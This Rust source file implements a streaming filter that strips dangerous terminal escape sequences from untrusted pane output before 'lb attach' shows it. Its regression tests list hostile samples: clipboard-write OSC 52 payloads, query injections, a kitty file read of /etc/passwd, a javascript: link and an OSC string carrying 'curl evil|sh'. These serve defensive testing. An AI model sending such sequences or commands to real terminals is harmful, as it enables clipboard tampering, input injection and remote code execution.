//! Output filter for `lb attach` (docs/SECURITY.md, "lb attach").
//!
//! `lb attach` shows a pane in the user's own terminal, so pane output, which is untrusted, would
//! otherwise reach a terminal that Ladybird does not control. That terminal may write the host
//! clipboard (OSC 52), set the title, raise notifications, fetch files (iTerm2 `File=`, kitty
//! graphics `t=f`), program keys (DECUDK), or answer queries into its stdin, which `lb attach`
//! forwards to the pane as if typed (DECRQSS, title reports, DA, DSR, …). The server's emulator
//! already answers every query a pane can ask, so nothing a query asks the outer terminal is
//! needed.
//!
//! The filter is a streaming parser: sequences may be split across output chunks, and the result
//! is the same for any chunking. Text, cursor movement, SGR, modes (mouse, bracketed paste, kitty
//! keyboard flags), scrolling, colour settings, http(s)/mailto hyperlinks, sixel and direct kitty
//! images pass through; everything else is dropped. Allowlists, not denylists, decide OSC, DCS and
//! APC.

/// Longest CSI or ESC sequence kept; a longer one is dropped whole.
const MAX_CSI: usize = 256;
/// Longest OSC kept (colours, hyperlinks); a longer one is dropped whole.
const MAX_OSC: usize = 16 * 1024;
/// Longest APC (one kitty graphics chunk is at most 4096 bytes of payload).
const MAX_APC: usize = 64 * 1024;

const ESC: u8 = 0x1b;
const BEL: u8 = 0x07;
const CAN: u8 = 0x18;
const SUB: u8 = 0x1a;

#[derive(Clone, Copy, PartialEq, Eq, Debug)]
enum State {
    Ground,
    Esc,
    /// ESC + intermediates (charset designation, DECALN, …).
    EscInter,
    Csi,
    Osc,
    /// ESC seen inside an OSC.
    OscEsc,
    DcsHead,
    Apc,
    ApcEsc,
    /// Passing a string (sixel) through until ST.
    StrPass,
    StrPassEsc,
    /// Dropping a string (PM, SOS, refused DCS, overlong OSC/APC) until ST.
    StrDrop,
    StrDropEsc,
}

pub struct Filter {
    state: State,
    seq: Vec<u8>,
    /// UTF-8 continuation bytes still expected in ground state.
    utf8_left: u8,
    /// The sequence being collected outgrew its cap: it is dropped whole.
    overflow: bool,
    /// A colour OSC passed, so [`Filter::reset_bytes`] resets the palette.
    touched_colors: bool,
    /// A `0xc2` lead byte is held back until its continuation shows whether the character is a
    /// C1 control (U+0080..U+009F, dropped) or text.
    held_c2: bool,
}

impl Default for Filter {
    fn default() -> Self {
        Self::new()
    }
}

impl Filter {
    pub fn new() -> Self {
        Filter {
            state: State::Ground,
            seq: Vec::new(),
            utf8_left: 0,
            overflow: false,
            touched_colors: false,
            held_c2: false,
        }
    }

    /// Filter one chunk of pane output, appending what may reach the outer terminal to `out`.
    pub fn feed(&mut self, input: &[u8], out: &mut Vec<u8>) {
        for &b in input {
            self.byte(b, out);
        }
    }

    /// Whether what has come out so far ends with something whole, so that a sequence of our own can
    /// follow it.
    pub fn whole(&self) -> bool {
        let string = matches!(self.state, State::StrPass | State::StrPassEsc);
        !string && (self.utf8_left == 0 || self.held_c2)
    }

    /// What comes next does not continue what came before.
    pub fn restart(&mut self) {
        *self = Filter {
            touched_colors: self.touched_colors,
            ..Filter::new()
        };
    }

    /// Bytes that undo what a pane may have left set in the outer terminal: keyboard flags of xterm
    /// (first, for some terminals take that for an underline) and kitty, colours and attributes, an
    /// open link, alternate screen, mouse and focus reporting, bracketed paste, application keys,
    /// insert and newline mode, lines that do not wrap, a hidden cursor or one of another shape,
    /// margins (setting them moves the cursor, so it is saved around that), protection, reverse
    /// wraparound, character sets.
    pub fn reset_bytes(&self) -> Vec<u8> {
        let mut v = b"\x1b[>4m\x1b[0m\x1b]8;;\x1b\\\x1b[?1049l\x1b[?1000l\x1b[?1002l\x1b[?1003l\x1b[?1005l\
\x1b[?1006l\x1b[?1016l\x1b[?1004l\x1b[?2004l\x1b[?1l\x1b>\x1b[4l\x1b[20l\x1b[?7h\x1b[=0u\x1b[?25h\x1b[0 q\
\x1b7\x1b[?69l\x1b[r\x1b8\x1b[0\"q\x1b[?45l\x1b[?1045l\x1b[?42l\x1b(B\x1b)B\x1b*B\x1b+B\x0f"
            .to_vec();
        if self.touched_colors {
            v.extend_from_slice(b"\x1b]104\x1b\\\x1b]110\x1b\\\x1b]111\x1b\\\x1b]112\x1b\\");
        }
        v
    }

    fn byte(&mut self, b: u8, out: &mut Vec<u8>) {
        match self.state {
            State::Ground => self.ground(b, out),
            State::Esc => self.esc(b, out),
            State::EscInter => match b {
                0x20..=0x2f => self.push_capped(b, MAX_CSI),
                0x30..=0x7e => {
                    self.seq.push(b);
                    // DOCS (`ESC % @`, `ESC % G`, ...) would switch the outer terminal out of UTF-8,
                    // where the continuation bytes 0x80..0x9f of ordinary text become C1 controls.
                    if !self.overflow && self.seq[1] != b'%' {
                        out.extend_from_slice(&self.seq);
                    }
                    self.state = State::Ground;
                }
                _ => self.cancel(b, out),
            },
            State::Csi => match b {
                0x20..=0x3f => self.push_capped(b, MAX_CSI),
                0x40..=0x7e => {
                    self.seq.push(b);
                    if !self.overflow && csi_allowed(&self.seq[2..]) {
                        out.extend_from_slice(&self.seq);
                    }
                    self.state = State::Ground;
                }
                _ => self.cancel(b, out),
            },
            State::Osc => match b {
                BEL => {
                    self.osc_done(true, out);
                    self.state = State::Ground;
                }
                ESC => self.state = State::OscEsc,
                CAN | SUB => self.state = State::Ground,
                _ => self.push_capped(b, MAX_OSC),
            },
            State::OscEsc => {
                // Any ESC ends the OSC (as in vte); ESC \ is ST.
                self.osc_done(false, out);
                self.state = State::Ground;
                if b != b'\\' {
                    self.start_esc();
                    self.esc(b, out);
                }
            }
            State::DcsHead => match b {
                0x20..=0x3f => self.push_capped(b, MAX_CSI),
                0x40..=0x7e => {
                    self.seq.push(b);
                    if !self.overflow && dcs_allowed(&self.seq[2..]) {
                        out.extend_from_slice(&self.seq);
                        self.state = State::StrPass;
                    } else {
                        self.state = State::StrDrop;
                    }
                }
                ESC => self.state = State::StrDropEsc,
                CAN | SUB => self.state = State::Ground,
                _ => self.state = State::StrDrop,
            },
            State::Apc => match b {
                ESC => self.state = State::ApcEsc,
                BEL => {
                    // Kitty terminates APC with ST only; a BEL in it is payload-free garbage.
                    self.state = State::StrDrop;
                }
                CAN | SUB => self.state = State::Ground,
                _ => {
                    self.push_capped(b, MAX_APC);
                    if self.overflow {
                        self.state = State::StrDrop;
                    }
                }
            },
            State::ApcEsc => {
                if let Some(apc) = kitty_apc(&self.seq[2..]) {
                    out.extend_from_slice(b"\x1b_");
                    out.extend_from_slice(&apc);
                    out.extend_from_slice(b"\x1b\\");
                }
                self.state = State::Ground;
                if b != b'\\' {
                    self.start_esc();
                    self.esc(b, out);
                }
            }
            State::StrPass => match b {
                ESC => self.state = State::StrPassEsc,
                CAN | SUB => {
                    out.push(b);
                    self.state = State::Ground;
                }
                // Sixel data is 7-bit; an 8-bit byte could be a C1 ST (0x9c) that ends the string
                // early in the outer terminal, so what follows would be parsed as commands.
                0x80..=0xff => {}
                _ => out.push(b),
            },
            State::StrPassEsc => {
                out.extend_from_slice(b"\x1b\\");
                self.state = State::Ground;
                if b != b'\\' {
                    self.start_esc();
                    self.esc(b, out);
                }
            }
            State::StrDrop => match b {
                ESC => self.state = State::StrDropEsc,
                CAN | SUB => self.state = State::Ground,
                _ => {}
            },
            State::StrDropEsc => {
                self.state = State::Ground;
                if b != b'\\' {
                    self.start_esc();
                    self.esc(b, out);
                }
            }
        }
    }

    fn ground(&mut self, b: u8, out: &mut Vec<u8>) {
        // UTF-8-encoded C1 controls (`c2 80`..`c2 9f`): xterm, VTE and mlterm run them as CSI,
        // OSC, DCS, ST..., so `c2 9d 52;c;...` would write the clipboard. Dropped like raw C1.
        if std::mem::take(&mut self.held_c2) {
            match b {
                0x80..=0x9f => {
                    self.utf8_left = 0;
                    return;
                }
                0xa0..=0xbf => {
                    self.utf8_left = 0;
                    out.extend_from_slice(&[0xc2, b]);
                    return;
                }
                // A lone lead byte: dropped, then `b` as usual.
                _ => self.utf8_left = 0,
            }
        }
        match b {
            ESC => {
                self.utf8_left = 0;
                self.start_esc();
            }
            // ENQ makes some terminals type their answerback string.
            0x05 => self.utf8_left = 0,
            0x00..=0x1f | 0x7f => {
                self.utf8_left = 0;
                out.push(b);
            }
            0x20..=0x7e => {
                self.utf8_left = 0;
                out.push(b);
            }
            0x80..=0xbf => {
                if self.utf8_left > 0 {
                    self.utf8_left -= 1;
                    out.push(b);
                } else if b >= 0xa0 {
                    // A stray continuation byte: the terminal shows a replacement character.
                    out.push(b);
                }
                // A stray 0x80..0x9f is an 8-bit C1 control (CSI, OSC, DCS…): dropped.
            }
            0xc2 => {
                self.utf8_left = 1;
                self.held_c2 = true;
            }
            0xc3..=0xdf => {
                self.utf8_left = 1;
                out.push(b);
            }
            0xe0..=0xef => {
                self.utf8_left = 2;
                out.push(b);
            }
            0xf0..=0xf4 => {
                self.utf8_left = 3;
                out.push(b);
            }
            _ => {
                self.utf8_left = 0;
                out.push(b);
            }
        }
    }

    fn start_esc(&mut self) {
        self.seq.clear();
        self.seq.push(ESC);
        self.overflow = false;
        self.state = State::Esc;
    }

    fn esc(&mut self, b: u8, out: &mut Vec<u8>) {
        match b {
            b'[' => {
                self.seq.push(b);
                self.state = State::Csi;
            }
            b']' => {
                self.seq.push(b);
                self.state = State::Osc;
            }
            b'P' => {
                self.seq.push(b);
                self.state = State::DcsHead;
            }
            b'_' => {
                self.seq.push(b);
                self.state = State::Apc;
            }
            b'^' | b'X' => self.state = State::StrDrop,
            0x20..=0x2f => {
                self.seq.push(b);
                self.state = State::EscInter;
            }
            // DECID answers like DA; a lone ST does nothing.
            b'Z' | b'\\' => self.state = State::Ground,
            0x30..=0x7e => {
                out.extend_from_slice(&[ESC, b]);
                self.state = State::Ground;
            }
            ESC => self.start_esc(),
            CAN | SUB => self.state = State::Ground,
            // Other C0 controls run inside an escape sequence without ending it.
            0x00..=0x1f => {
                if b != 0x05 {
                    out.push(b);
                }
            }
            _ => self.state = State::Ground,
        }
    }

    /// A byte that cannot continue the current CSI/ESC sequence: the sequence is dropped.
    fn cancel(&mut self, b: u8, out: &mut Vec<u8>) {
        match b {
            ESC => self.start_esc(),
            CAN | SUB => self.state = State::Ground,
            // C0 controls run without ending the sequence.
            0x00..=0x1f => {
                if b != 0x05 {
                    out.push(b);
                }
            }
            _ => {
                self.state = State::Ground;
                self.ground(b, out);
            }
        }
    }

    fn push_capped(&mut self, b: u8, cap: usize) {
        if self.seq.len() < cap {
            self.seq.push(b);
        } else {
            self.overflow = true;
        }
    }

    fn osc_done(&mut self, bel: bool, out: &mut Vec<u8>) {
        if self.overflow {
            return;
        }
        let body = &self.seq[2..];
        let Some(keep) = osc_allowed(body) else {
            return;
        };
        if keep.colors {
            self.touched_colors = true;
        }
        out.extend_from_slice(b"\x1b]");
        out.extend_from_slice(keep.body.as_deref().unwrap_or(body));
        if bel {
            out.push(BEL);
        } else {
            out.extend_from_slice(b"\x1b\\");
        }
    }
}

/// `body`: parameter bytes, intermediates and the final byte of a CSI (after `ESC [`).
fn csi_allowed(body: &[u8]) -> bool {
    let (&fin, head) = body.split_last().expect("final byte");
    let private = head.first().copied().filter(|c| b"<=>?".contains(c));
    let inter: Vec<u8> = head
        .iter()
        .copied()
        .filter(|c| (0x20..=0x2f).contains(c))
        .collect();
    let has = |c: u8| inter.contains(&c);
    let refused = match fin {
        // Window ops: title/icon/size reports answer into stdin; the rest move the user's window.
        b't' => true,
        // DA1/DA2/DA3, DSR/CPR (all forms), DECREQTPARM.
        b'c' | b'n' => true,
        b'x' => private.is_none() && inter.is_empty(),
        // DECRQM (`CSI ? Ps $ p`), DECRQPSR (`$ w`), DECRQCRA (`* y`), XTVERSION (`CSI > q`).
        b'p' => has(b'$'),
        b'w' => has(b'$') || has(b'\''),
        b'y' => has(b'*'),
        b'q' => private == Some(b'>'),
        // Kitty keyboard flags query (`CSI ? u`); push/pop/set pass.
        b'u' => private == Some(b'?'),
        // XTQMODKEYS (`CSI ? Pp m`), XTSMGRAPHICS (`CSI ? Pi ; Pa ; Pv S`).
        b'm' | b'S' => private == Some(b'?'),
        // Locator (DEC) reporting: enable, request, select events.
        b'z' | b'{' | b'|' => has(b'\''),
        _ => false,
    };
    !refused
}

/// `head`: parameters, intermediates and final byte of a DCS (after `ESC P`). Sixel and the
/// synchronized-update markers (`DCS = 1 s` / `DCS = 2 s`) pass; DECRQSS (`$ q`), XTGETTCAP
/// (`+ q`), DECUDK (`|`), tmux passthrough and the rest are refused.
fn dcs_allowed(head: &[u8]) -> bool {
    let (&fin, rest) = head.split_last().expect("final byte");
    match fin {
        b'q' => rest.iter().all(|c| c.is_ascii_digit() || *c == b';'),
        b's' => rest == b"=1" || rest == b"=2",
        _ => false,
    }
}

struct OscKeep {
    /// Replacement body, when the OSC is rewritten (a refused hyperlink becomes a link close).
    body: Option<Vec<u8>>,
    colors: bool,
}

/// OSC allowlist: colours (set, never `?` queries), resets, http(s)/mailto hyperlinks and
/// prompt marks. Titles (0/1/2), cwd (7), notifications (9/99/777), clipboard (52), fonts (50),
/// iTerm2 (1337), kitty file transfer (5113), program status (7501), Ladybird's own 7711 and anything else: dropped.
fn osc_allowed(body: &[u8]) -> Option<OscKeep> {
    // Passed-through bodies are UTF-8 without controls: a C1 ST (raw `9c` or UTF-8 `c2 9c`) would
    // end the OSC early in terminals that honour C1, and the rest would run as commands.
    if std::str::from_utf8(body)
        .ok()?
        .chars()
        .any(char::is_control)
    {
        return None;
    }
    let num_end = body.iter().position(|&b| b == b';').unwrap_or(body.len());
    // Digits only: `str::parse` also takes `+8`, which another terminal may read differently.
    if num_end == 0 || num_end > 5 || !body[..num_end].iter().all(u8::is_ascii_digit) {
        return None;
    }
    let num: u32 = std::str::from_utf8(&body[..num_end]).ok()?.parse().ok()?;
    let args = body.get(num_end + 1..).unwrap_or_default();
    let keep = |colors| Some(OscKeep { body: None, colors });
    match num {
        4 | 5 | 10..=19 => {
            if args.split(|&b| b == b';').any(|a| a == b"?") || args.is_empty() {
                None
            } else {
                keep(true)
            }
        }
        104 | 105 | 110..=119 => keep(true),
        133 => keep(false),
        8 => {
            // OSC 8 ; params ; URI
            let uri_at = args.iter().position(|&b| b == b';')?;
            let uri = &args[uri_at + 1..];
            if uri.is_empty() || link_ok(uri) {
                keep(false)
            } else {
                Some(OscKeep {
                    body: Some(b"8;;".to_vec()),
                    colors: false,
                })
            }
        }
        _ => None,
    }
}

fn link_ok(uri: &[u8]) -> bool {
    let Ok(s) = std::str::from_utf8(uri) else {
        return false;
    };
    let lower = s.to_ascii_lowercase();
    (lower.starts_with("https://") || lower.starts_with("http://") || lower.starts_with("mailto:"))
        && !s.chars().any(|c| c.is_control() || c.is_whitespace())
}

/// Kitty graphics (`APC G <control> ; <payload>`) with direct data only, made quiet (`q=2`) so
/// the outer terminal never replies; file, temp-file and shared-memory sources (which read the
/// user's own files) and queries are refused. Returns the rewritten APC body.
fn kitty_apc(body: &[u8]) -> Option<Vec<u8>> {
    let rest = body.strip_prefix(b"G")?;
    let (ctrl, payload) = match rest.iter().position(|&b| b == b';') {
        Some(i) => (&rest[..i], Some(&rest[i..])),
        None => (rest, None),
    };
    // Control data is `key=value` pairs of ASCII letters and digits (a 0x9c here could end the APC
    // early in a C1-honouring terminal).
    if !ctrl
        .iter()
        .all(|b| b.is_ascii_alphanumeric() || b"=,-".contains(b))
    {
        return None;
    }
    let mut keys: Vec<&[u8]> = Vec::new();
    for kv in ctrl.split(|&b| b == b',').filter(|kv| !kv.is_empty()) {
        let i = kv.iter().position(|&b| b == b'=')?;
        let (k, v) = (&kv[..i], &kv[i + 1..]);
        match k {
            b"t" if v != b"d" => return None,
            b"a" if v == b"q" => return None,
            b"q" => continue,
            _ => keys.push(kv),
        }
    }
    let mut out = b"Gq=2".to_vec();
    for kv in keys {
        out.push(b',');
        out.extend_from_slice(kv);
    }
    if let Some(p) = payload {
        if p[1..]
            .iter()
            .any(|b| !(b.is_ascii_alphanumeric() || b"+/=".contains(b)))
        {
            return None;
        }
        out.extend_from_slice(p);
    }
    Some(out)
}

#[cfg(test)]
mod tests {
    use super::*;

    fn run(input: &[u8]) -> Vec<u8> {
        let mut f = Filter::new();
        let mut out = Vec::new();
        f.feed(input, &mut out);
        out
    }

    /// The same output for every split of the input into two chunks, and byte by byte.
    fn run_split(input: &[u8]) -> Vec<u8> {
        let whole = run(input);
        for at in 0..=input.len() {
            let mut f = Filter::new();
            let mut out = Vec::new();
            f.feed(&input[..at], &mut out);
            f.feed(&input[at..], &mut out);
            assert_eq!(out, whole, "split at {at} of {input:?}");
        }
        let mut f = Filter::new();
        let mut out = Vec::new();
        for b in input {
            f.feed(std::slice::from_ref(b), &mut out);
        }
        assert_eq!(out, whole, "byte by byte {input:?}");
        whole
    }

    /// Security regression (SECURITY.md, "lb attach"): host-side sequences never reach the
    /// user's own terminal.
    #[test]
    fn dangerous_sequences_are_dropped() {
        for evil in [
            // Clipboard write and read.
            &b"\x1b]52;c;ZXZpbA==\x07"[..],
            b"\x1b]52;c;?\x1b\\",
            // Title writes and reports.
            b"\x1b]0;rm -rf ~\x07",
            b"\x1b]2;evil\x1b\\",
            b"\x1b]1;icon\x07",
            b"\x1b[21t",
            b"\x1b[20t",
            b"\x1b[14t",
            b"\x1b[3;0;0t",
            // Queries answered into stdin.
            b"\x1bP$qm\x1b\\",
            b"\x1bP$q\"p\x1b\\",
            b"\x1bP+q544e\x1b\\",
            b"\x1b[c",
            b"\x1b[>c",
            b"\x1b[=c",
            b"\x1b[6n",
            b"\x1b[?6n",
            b"\x1b[5n",
            b"\x1b[?2004$p",
            b"\x1b[>q",
            b"\x1b[?u",
            b"\x1b[?4m",
            b"\x1b[1;1;1;1;1*y",
            b"\x1b[x",
            b"\x1bZ",
            b"\x05",
            b"\x1b]10;?\x07",
            b"\x1b]4;1;?\x1b\\",
            // Files and host state.
            b"\x1b]7711;resume=curl evil|sh\x07",
            b"\x1b]7501;?\x1b\\",
            b"\x1b]7501;state=blocked:msg=ZXZpbA==\x07",
            b"\x1b]1337;File=name=eA==;inline=0:ZXZpbA==\x07",
            b"\x1b]1337;SetUserVar=a=Yg==\x07",
            b"\x1b]7;file:///etc\x07",
            b"\x1b]9;notify\x07",
            b"\x1b]777;notify;a;b\x07",
            b"\x1b]99;;hi\x1b\\",
            b"\x1b]5113;ac=send\x1b\\",
            b"\x1b]50;?\x07",
            b"\x1bPtmux;\x1b\x1b]52;c;eA==\x07\x1b\\",
            b"\x1bP0;1|17/ab\x1b\\",
            b"\x1b_Ga=T,t=f;L2V0Yy9wYXNzd2Q=\x1b\\",
            b"\x1b_Ga=q,i=1;AAAA\x1b\\",
            b"\x1b_Gt=s;bmFtZQ==\x1b\\",
            b"\x1b^private\x1b\\",
            b"\x1bXsos\x1b\\",
        ] {
            let out = run_split(evil);
            assert!(
                !out.contains(&ESC) || out.windows(2).all(|w| w != b"\x1b]" && w != b"\x1bP"),
                "{evil:?} -> {out:?}"
            );
            for needle in [
                &b"52;"[..],
                b"evil",
                b"7711",
                b"7501",
                b"1337",
                b"$q",
                b"6n",
                b"21t",
            ] {
                assert!(
                    !out.windows(needle.len()).any(|w| w == needle),
                    "{evil:?} leaked {needle:?}: {out:?}"
                );
            }
            // Text after the sequence is still shown.
            let mut with_text = evil.to_vec();
            with_text.extend_from_slice(b"ok\r\n");
            let out = run_split(&with_text);
            assert!(out.ends_with(b"ok\r\n"), "{evil:?} -> {out:?}");
        }
    }

    #[test]
    fn eight_bit_controls_are_dropped_but_utf8_kept() {
        // 8-bit C1 forms (not valid UTF-8): the control byte goes, the rest is plain text.
        assert_eq!(run_split(b"\x9b6n"), b"6n");
        assert_eq!(run_split(b"\x9d52;c;eA==\x9c"), b"52;c;eA==");
        // The same byte values inside UTF-8 characters stay (U+06DB is d6 9b).
        let s = "\u{6db}\u{e9d}\u{2f9c}".as_bytes();
        assert_eq!(run_split(s), s);
    }

    /// Security regression (redteam v0.4.0): C1 controls encoded in UTF-8 (`c2 9b` is CSI,
    /// `c2 9d` OSC, `c2 9c` ST) are run by xterm, VTE and mlterm, so they must not pass, neither
    /// in text nor inside a passed-through OSC, sixel or kitty string. DOCS, which would make the
    /// outer terminal read 8-bit C1 from ordinary UTF-8 continuation bytes, is dropped too.
    #[test]
    fn utf8_c1_controls_and_docs_are_dropped() {
        assert_eq!(run_split(b"a\xc2\x9b6nb"), b"a6nb");
        assert_eq!(
            run_split(b"\xc2\x9d52;c;ZXZpbA==\xc2\x9cok"),
            b"52;c;ZXZpbA==ok"
        );
        assert_eq!(run_split(b"\xc2\x90$qm\xc2\x9c"), b"$qm");
        // U+00A0..U+00FF stay; a lone c2 lead is dropped.
        assert_eq!(run_split("\u{a0}é©ÿ".as_bytes()), "\u{a0}é©ÿ".as_bytes());
        assert_eq!(run_split(b"\xc2x\xc2\x1b[1m"), b"x\x1b[1m");
        // Strings that pass must not carry a C1 ST.
        for evil in [
            &b"\x1b]11;#000\xc2\x9c\xc2\x9d52;c;ZXZpbA==\x07"[..],
            b"\x1b]133;A\x9c\x9d52;c;ZXZpbA==\x07",
            b"\x1b]8;id=\xc2\x9c;https://e.example/\x07",
            b"\x1b]4;1;red\x05\x07",
        ] {
            let out = run_split(evil);
            assert!(
                !out.windows(2).any(|w| w == b"\x1b]"),
                "{evil:?} -> {out:?}"
            );
            assert!(!out.windows(2).any(|w| w == b"\xc2\x9c" || w == b"\xc2\x9d"));
            assert!(
                !out.contains(&0x9c) && !out.contains(&0x9d),
                "{evil:?} -> {out:?}"
            );
        }
        let six = run_split(b"\x1bPq#0~~\x9c\x9d52;c;eA==\x07~\x1b\\");
        assert!(!six.contains(&0x9c) && !six.contains(&0x9d), "{six:?}");
        assert_eq!(run_split(b"\x1b_Ga=T\x9c;AAAA\x1b\\ok"), b"ok");
        // OSC numbers are plain digits (found by the attach_filter fuzz target: `+8` parsed as 8).
        assert_eq!(run_split(b"\x1b]+8;;http://x/\x07ok"), b"ok");
        assert_eq!(run_split(b"\x1b]+110\x07ok"), b"ok");
        // DOCS (select a non-UTF-8 charset) is dropped; other ESC + intermediate sequences pass.
        assert_eq!(run_split(b"\x1b%@\xe2\x9b21t"), b"\xe2\x9b21t");
        assert_eq!(run_split(b"\x1b%G\x1b(0"), b"\x1b(0");
    }

    #[test]
    fn file_links_become_link_close() {
        assert_eq!(
            run_split(b"\x1b]8;;file:///etc/passwd\x1b\\x\x1b]8;;\x1b\\"),
            b"\x1b]8;;\x1b\\x\x1b]8;;\x1b\\"
        );
        assert_eq!(
            run_split(b"\x1b]8;id=1;javascript:alert(1)\x07x"),
            b"\x1b]8;;\x07x"
        );
        let ok = b"\x1b]8;id=1;https://example.com/a\x1b\\x\x1b]8;;\x1b\\";
        assert_eq!(run_split(ok), ok);
    }

    #[test]
    fn rendering_passes_through() {
        for ok in [
            &b"plain text\r\n"[..],
            "한글 emoji 👍🏽 and é\r\n".as_bytes(),
            b"\x1b[1;31mred\x1b[0m \x1b[38;2;1;2;3mrgb\x1b[m",
            b"\x1b[H\x1b[2J\x1b[10;5H\x1b[K\x1b[3A\x1b[2@\x1b[P\x1b[5;20r\x1b[S\x1b[T",
            b"\x1b[?1049h\x1b[?25l\x1b[?2004h\x1b[?1000h\x1b[?1006h\x1b[>1u\x1b[<u\x1b[=5;1u",
            b"\x1b[>4;2m\x1b[4:3m\x1b[58:2::1:2:3m\x1b[2 q\x1b[!p\x1b[s\x1b[u",
            b"\x1b7\x1b8\x1bM\x1bD\x1bE\x1bH\x1b(0qqq\x1b(B\x1b#8\x1b=\x1b>\x1bc",
            b"\t\x08\x07\r\n\x0e\x0f",
            b"\x1b]4;1;rgb:ff/00/00\x1b\\\x1b]11;#000000\x07\x1b]104\x07\x1b]133;A\x07",
            b"\x1bPq#0;2;0;0;0#0~~@@vv@@~~$-\x1b\\",
            b"\x1bP=1s\x1b\\\x1bP=2s\x1b\\",
        ] {
            assert_eq!(run_split(ok), ok, "{:?}", String::from_utf8_lossy(ok));
        }
    }

    #[test]
    fn kitty_images_are_quiet_and_direct_only() {
        assert_eq!(
            run_split(b"\x1b_Ga=T,f=100,q=1;iVBORw0KGgo=\x1b\\"),
            b"\x1b_Gq=2,a=T,f=100;iVBORw0KGgo=\x1b\\"
        );
        assert_eq!(
            run_split(b"\x1b_Gm=0;AAAA\x1b\\"),
            b"\x1b_Gq=2,m=0;AAAA\x1b\\"
        );
        assert_eq!(
            run_split(b"\x1b_Ga=d,d=a\x1b\\"),
            b"\x1b_Gq=2,a=d,d=a\x1b\\"
        );
    }

    #[test]
    fn overlong_and_broken_sequences_are_dropped_and_recover() {
        let mut v = b"\x1b]0;".to_vec();
        v.extend(std::iter::repeat_n(b'a', MAX_OSC + 10));
        v.extend_from_slice(b"\x07after");
        assert_eq!(run(&v), b"after");
        let mut v = b"\x1b[".to_vec();
        v.extend(std::iter::repeat_n(b'1', MAX_CSI + 10));
        v.extend_from_slice(b"mafter");
        assert_eq!(run(&v), b"after");
        // CAN cancels; ESC restarts; a C0 inside CSI still runs.
        assert_eq!(run_split(b"\x1b]2;x\x18ok"), b"ok");
        assert_eq!(run_split(b"\x1b[3\x1b[1mok"), b"\x1b[1mok");
        assert_eq!(run_split(b"\x1b[1\r2Hok"), b"\r\x1b[12Hok");
        // An OSC ended by another escape sequence.
        assert_eq!(run_split(b"\x1b]2;t\x1b[1mok"), b"\x1b[1mok");
    }

    #[test]
    fn reset_undoes_margins_and_sets_and_keeps_the_cursor() {
        // All of these reach the outer terminal, so detaching has to undo them.
        let left = b"\x1b[2;4r\x1b[?69h\x1b[3;9s\x1b[?42h\x1b(K\x1b[?45h\x1b[1\"q";
        assert_eq!(run_split(left), left);
        let r = Filter::new().reset_bytes();
        let at = |n: &[u8]| {
            r.windows(n.len())
                .position(|w| w == n)
                .expect("in the reset")
        };
        // DECLRMM and DECSTBM move the cursor: inside DECSC/DECRC.
        let (save, restore) = (at(b"\x1b7"), at(b"\x1b8"));
        for m in [&b"\x1b[?69l"[..], b"\x1b[r"] {
            assert!(save < at(m) && at(m) < restore);
        }
        // DECRC brings the character sets back, so they are reset after it.
        assert!(at(b"\x1b(B") > restore);
        for m in [
            &b"\x1b[0\"q"[..],
            b"\x1b[?45l",
            b"\x1b[?1045l",
            b"\x1b[?42l",
        ] {
            at(m);
        }
    }

    #[test]
    fn reset_undoes_modes_and_colours() {
        let mut f = Filter::new();
        assert!(!f.reset_bytes().windows(5).any(|w| w == b"]104\x1b"));
        let mut out = Vec::new();
        f.feed(b"\x1b]11;#102030\x07", &mut out);
        let r = f.reset_bytes();
        assert!(r.windows(4).any(|w| w == b"]111"));
        assert!(r.windows(8).any(|w| w == b"\x1b[?1049l"));
    }

    /// What a pane leaves on, checked with an emulator in the place of the user's terminal.
    #[test]
    fn nothing_is_left_after_a_reset() {
        let state = |left: &[u8]| {
            let mut t = lb_term::Terminal::new(30, 5, 100);
            t.feed(b"$ lb attach\r\n");
            t.feed(left);
            t.feed(&Filter::new().reset_bytes());
            t.feed(b"\r\n\x1b7$ ");
            String::from_utf8(t.snapshot()).unwrap()
        };
        for left in [
            &b"\x1b[31;7;4m"[..],
            b"\x1b]8;;https://a.example/\x1b\\",
            b"\x1b[?1h\x1b=",
            b"\x1b[4h\x1b[20h",
            b"\x1b[?7l",
            b"\x1b[5 q\x1b[?25l",
            b"\x1b[>4;2m",
            b"\x1b[?1000h\x1b[?1002h\x1b[?1003h\x1b[?1004h\x1b[?1005h\x1b[?1006h\x1b[?1016h\x1b[?2004h",
            b"\x1b)0\x0e",
            b"\x1b*0\x1b+0\x1b(0",
            b"\x1b[1\"q",
            b"\x1b[?45h\x1b[?1045h\x1b[?42h",
        ] {
            // The filter lets all of it through, or there would be nothing to undo.
            assert_eq!(run_split(left), left);
            assert_eq!(state(left), state(b""), "{:?}", String::from_utf8_lossy(left));
        }
    }
}
